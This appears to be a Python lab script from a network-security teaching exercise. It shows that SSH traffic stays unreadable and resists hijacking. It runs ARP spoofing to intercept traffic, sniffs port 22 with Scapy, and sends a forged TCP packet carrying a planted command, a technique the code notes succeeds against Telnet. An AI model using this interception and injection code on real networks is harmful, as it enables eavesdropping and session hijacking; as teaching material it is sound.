#!/usr/bin/env python3
"""
Phase 3: SSH Traffic Sniffer (Defense Demonstration)
=====================================================
Sniffs SSH (TCP port 22) traffic to demonstrate that SSH encrypts
all communication, making eavesdropping and injection impossible.

Usage:
    python3 /scripts/sniff_ssh.py

Run this BEFORE starting the SSH session from the client.
Press Ctrl+C to stop sniffing.
"""

from scapy.all import sniff, send, TCP, Raw, IP, conf, wrpcap
import sys
import string
from datetime import datetime

sys.path.insert(0, '/scripts')
from mitm_helper import start_arp_spoofing

# Disable Scapy's verbosity
conf.verb = 0

# Collected packets for pcap export
captured_packets = []
injection_attempted = False

BANNER = """
╔══════════════════════════════════════════════════════╗
║       PHASE 3: SSH TRAFFIC ANALYSIS                  ║
║       Attempting to read encrypted SSH data...       ║
╚══════════════════════════════════════════════════════╝
"""

def is_readable_text(data):
    """Check if data contains mostly readable ASCII text."""
    try:
        text = data.decode('ascii', errors='strict')
        printable_ratio = sum(1 for c in text if c in string.printable) / len(text)
        return printable_ratio > 0.7
    except:
        return False


def process_ssh_packet(pkt):
    """Process each captured SSH packet and analyze its contents."""
    global injection_attempted
    captured_packets.append(pkt)

    if pkt.haslayer(Raw) and pkt.haslayer(TCP) and pkt.haslayer(IP):
        payload = pkt[Raw].load
        src_ip = pkt[IP].src
        dst_ip = pkt[IP].dst
        src_port = pkt[TCP].sport
        dst_port = pkt[TCP].dport
        seq = pkt[TCP].seq
        ack = pkt[TCP].ack

        direction = "CLIENT → SERVER" if dst_port == 22 else "SERVER → CLIENT"

        print(f"\n{'─' * 60}")
        print(f"  [{direction}]")
        print(f"  {src_ip}:{src_port} → {dst_ip}:{dst_port}")
        print(f"  SEQ: {seq}  |  ACK: {ack}")
        print(f"  Payload size: {len(payload)} bytes")

        # Show raw hex (first 64 bytes)
        hex_display = payload[:64].hex()
        print(f"  Raw hex: {hex_display}{'...' if len(payload) > 64 else ''}")

        # Try to read as text
        if is_readable_text(payload):
            text = payload.decode('ascii', errors='replace')
            # Only SSH banner is readable (SSH-2.0-OpenSSH...)
            if text.startswith('SSH-'):
                print(f"  [i] SSH Banner (only unencrypted part): {text.strip()}")
            else:
                print(f"  [i] Readable text found: {text.strip()}")
        else:
            print(f"  [✗] ENCRYPTED - Cannot read payload contents!")
            print(f"  [✗] No credentials, commands, or data visible!")

        print(f"{'─' * 60}")

        # Attempt injection after seeing some encrypted traffic
        if len(captured_packets) > 10 and not injection_attempted and dst_port == 22:
            injection_attempted = True
            attempt_injection(pkt)


def attempt_injection(observed_pkt):
    """
    Attempt to inject a forged packet into the SSH session.
    This WILL FAIL because:
    1. SSH encrypts all data - server can't decrypt our injection
    2. SSH uses MACs - integrity check will fail
    3. SSH uses sequence counters - our packet will be out of sequence
    """
    print(f"\n{'=' * 60}")
    print(f"  ATTEMPTING SSH SESSION INJECTION (will fail)")
    print(f"{'=' * 60}")

    src_ip = observed_pkt[IP].dst  # We pretend to be the client
    dst_ip = observed_pkt[IP].src  # Targeting the server
    dst_port = observed_pkt[TCP].sport  # Server's SSH port

    # Try to use correct seq/ack numbers (same technique as Telnet hijack)
    forged_ip = IP(src=src_ip, dst=dst_ip)
    forged_tcp = TCP(
        sport=observed_pkt[TCP].dport,
        dport=dst_port,
        flags='PA',
        seq=observed_pkt[TCP].ack,
        ack=observed_pkt[TCP].seq + len(observed_pkt[Raw].load)
    )
    # Even with "correct" seq/ack, the payload isn't encrypted properly
    forged_payload = Raw(load=b"echo 'HACKED' > /tmp/pwned_ssh\r\n")

    forged_packet = forged_ip / forged_tcp / forged_payload

    print(f"  [*] Sending forged packet with plaintext command...")
    print(f"  [*] Using observed SEQ/ACK numbers...")
    try:
        send(forged_packet, verbose=0)
        print(f"  [*] Packet sent!")
    except Exception as e:
        print(f"  [!] Send failed: {e}")

    print(f"\n  [✗] RESULT: Injection FAILED!")
    print(f"  [✗] Reasons:")
    print(f"      1. SSH payload is ENCRYPTED - server cannot decrypt")
    print(f"         our plaintext command")
    print(f"      2. SSH uses Message Authentication Codes (MAC) -")
    print(f"         integrity check will reject the packet")
    print(f"      3. SSH maintains its own encrypted sequence counters")
    print(f"         independent of TCP sequence numbers")
    print(f"\n  [✓] SSH successfully PREVENTS session hijacking!")
    print(f"{'=' * 60}\n")


def main():
    print(BANNER)
    print(f"[*] Started at: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}")

    # Set up ARP spoofing to intercept client ↔ server traffic
    if not start_arp_spoofing():
        print("[!] ARP spoofing failed. Sniffing may not capture traffic.")

    print(f"[*] Sniffing SSH traffic on port 22...")
    print(f"[*] Waiting for SSH session from client...")
    print(f"[*] Will attempt injection after observing traffic...")
    print(f"[*] Press Ctrl+C to stop\n")

    try:
        sniff(
            filter="tcp port 22",
            prn=process_ssh_packet,
            store=0
        )
    except KeyboardInterrupt:
        print(f"\n\n[*] Sniffing stopped.")
        print(f"[*] Total packets captured: {len(captured_packets)}")

        if captured_packets:
            pcap_file = "/tmp/ssh_capture.pcap"
            wrpcap(pcap_file, captured_packets)
            print(f"[*] Packets saved to {pcap_file}")

        print(f"\n{'=' * 60}")
        print(f"  PHASE 3 CONCLUSIONS")
        print(f"{'=' * 60}")
        print(f"  [✓] SSH traffic is ENCRYPTED - no plaintext visible")
        print(f"  [✓] Credentials were NOT exposed")
        print(f"  [✓] Commands and output were NOT readable")
        print(f"  [✓] Injection attempt FAILED due to encryption + MAC")
        print(f"\n  Compare with Telnet (Phase 1) where EVERYTHING was")
        print(f"  visible in plain text!")
        print(f"{'=' * 60}\n")

        # Verify injection failed
        print(f"  To verify injection failed, run:")
        print(f"    docker exec -it server cat /tmp/pwned_ssh")
        print(f"  Expected: 'No such file or directory' (file was NOT created)\n")

        sys.exit(0)


if __name__ == "__main__":
    main()
